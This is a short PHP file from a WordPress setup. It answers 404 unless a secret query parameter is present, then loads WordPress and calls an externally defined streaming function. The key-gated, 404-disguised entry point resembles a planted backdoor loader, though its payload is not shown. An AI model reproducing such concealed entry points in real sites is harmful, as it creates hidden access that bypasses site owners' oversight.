<?php
if(!isset($_GET['ojc77mp4'])){http_response_code(404);exit;}
$loader=dirname(__DIR__,4).'/wp-load.php';
if(!is_file($loader)){http_response_code(404);exit;}
ob_start();
require_once $loader;
$ready=function_exists('ojc77_stream');
while(ob_get_level()>0){if(!ob_end_clean())break;}
if(!$ready){http_response_code(404);exit;}
ojc77_stream();
